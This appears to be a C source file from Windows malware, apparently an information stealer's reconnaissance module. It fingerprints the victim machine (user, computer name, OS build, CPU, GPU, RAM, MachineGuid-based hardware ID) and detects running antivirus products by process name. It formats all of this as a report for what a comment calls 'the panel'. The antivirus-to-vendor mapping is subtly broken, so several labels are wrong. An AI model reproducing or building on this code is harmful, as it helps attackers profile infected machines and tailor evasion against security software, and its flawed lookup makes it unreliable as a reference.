#include "recon.h"

#include <stdio.h>
#include <string.h>
#include <time.h>
#include <windows.h>
#include <tlhelp32.h>

#include "util.h"

typedef LONG(WINAPI *rtl_get_version_t)(PRTL_OSVERSIONINFOW);

static void os_string(recon_report *r) {
    RTL_OSVERSIONINFOW vi = {0};
    vi.dwOSVersionInfoSize = sizeof vi;
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    rtl_get_version_t fn = ntdll ? (rtl_get_version_t)GetProcAddress(ntdll, "RtlGetVersion") : NULL;
    if (fn) fn(&vi);
    r->build = vi.dwBuildNumber;
    if (vi.dwBuildNumber >= 22000)
        snprintf(r->os, sizeof r->os, "Windows 11 (Build %lu)", vi.dwBuildNumber);
    else
        snprintf(r->os, sizeof r->os, "Windows 10 (Build %lu)", vi.dwBuildNumber);
}

static void cpu_string(recon_report *r) {
    HKEY k;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
                      "HARDWARE\\DESCRIPTION\\System\\CentralProcessor\\0",
                      0, KEY_READ, &k) == ERROR_SUCCESS) {
        DWORD cb = sizeof r->cpu, type = 0;
        RegQueryValueExA(k, "ProcessorNameString", NULL, &type, (LPBYTE)r->cpu, &cb);
        RegCloseKey(k);
    }
    if (!r->cpu[0]) snprintf(r->cpu, sizeof r->cpu, "unknown");
}

static void gpu_string(recon_report *r) {
    DISPLAY_DEVICEA dd = {0};
    dd.cb = sizeof dd;
    for (DWORD i = 0; EnumDisplayDevicesA(NULL, i, &dd, 0); ++i) {
        if (dd.StateFlags & DISPLAY_DEVICE_PRIMARY_DEVICE) {
            snprintf(r->gpu, sizeof r->gpu, "%s", dd.DeviceString);
            return;
        }
    }
    snprintf(r->gpu, sizeof r->gpu, "unknown");
}

static void av_string(recon_report *r) {
    static const char *vendors[] = {
        "Kaspersky", "Bitdefender", "Dr.Web", "ESET", "Avast", "AVG",
        "Avira", "Norton", "McAfee", "Windows Defender", NULL};
    static const char *procs[] = {
        "avp.exe", "avpui.exe", "bdagent.exe", "vsserv.exe", "dwnetfilter.exe",
        "egui.exe", "ekrn.exe", "avastui.exe", "avgui.exe", "avcenter.exe",
        "MSMpEng.exe", NULL};
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe = {0};
        pe.dwSize = sizeof pe;
        if (Process32FirstW(snap, &pe)) {
            do {
                char name[MAX_PATH];
                if (!WideCharToMultiByte(CP_ACP, 0, pe.szExeFile, -1, name, sizeof name, NULL, NULL))
                    continue;
                for (int i = 0; procs[i]; ++i) {
                    if (_stricmp(name, procs[i]) == 0) {
                        snprintf(r->antivirus, sizeof r->antivirus, "%s", vendors[i % 10]);
                        CloseHandle(snap);
                        return;
                    }
                }
            } while (Process32NextW(snap, &pe));
        }
        CloseHandle(snap);
    }
    snprintf(r->antivirus, sizeof r->antivirus, "none");
}

static void machine_ids(recon_report *r) {
    DWORD vol = 0;
    GetVolumeInformationA("C:\\", NULL, 0, &vol, NULL, NULL, NULL, 0);

    char guid[128] = {0};
    HKEY k;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
                      "SOFTWARE\\Microsoft\\Cryptography", 0,
                      KEY_READ | KEY_WOW64_64KEY, &k) == ERROR_SUCCESS) {
        DWORD cb = sizeof guid, type = 0;
        RegQueryValueExA(k, "MachineGuid", NULL, &type, (LPBYTE)guid, &cb);
        RegCloseKey(k);
    }

    char seed[512];
    snprintf(seed, sizeof seed, "%08lx|%s|%s", vol, guid, r->cpu);
    char full[33];
    util_md5_hex(seed, strlen(seed), full);
    /* the panel's HWID line is the first 16 hex characters, grouped */
    snprintf(r->hwid, sizeof r->hwid, "%.8s-%.8s", full, full + 8);
    snprintf(r->md5, sizeof r->md5, "%s", full);
}

void recon_run(recon_report *r) {
    memset(r, 0, sizeof *r);
    char name[64] = {0};
    DWORD n = sizeof name;
    GetComputerNameA(name, &n);
    snprintf(r->computer, sizeof r->computer, "%s", name);
    n = sizeof name;
    GetUserNameA(name, &n);
    snprintf(r->user, sizeof r->user, "%s", name);

    os_string(r);
    cpu_string(r);
    gpu_string(r);
    av_string(r);

    MEMORYSTATUSEX ms = {0};
    ms.dwLength = sizeof ms;
    if (GlobalMemoryStatusEx(&ms)) r->ram_mb = (unsigned)(ms.ullTotalPhys >> 20);

    SYSTEM_INFO si = {0};
    GetSystemInfo(&si);
    r->cores = si.dwNumberOfProcessors;

    _strtime_s(r->local_time, sizeof r->local_time);
    machine_ids(r);
}

void recon_format(const recon_report *r, char *buf, size_t n) {
    snprintf(buf, n,
             "HWID: %s\r\nMD5: %s\r\nWindows: %s\r\nLocal Time: %s\r\n"
             "computer: %s\\%s\r\ncpu: %s\r\ncores: %u threads\r\nram: %u MB\r\n"
             "gpu: %s\r\nantivirus: %s\r\n",
             r->hwid, r->md5, r->os, r->local_time, r->computer, r->user,
             r->cpu, r->cores, r->ram_mb, r->gpu, r->antivirus);
}
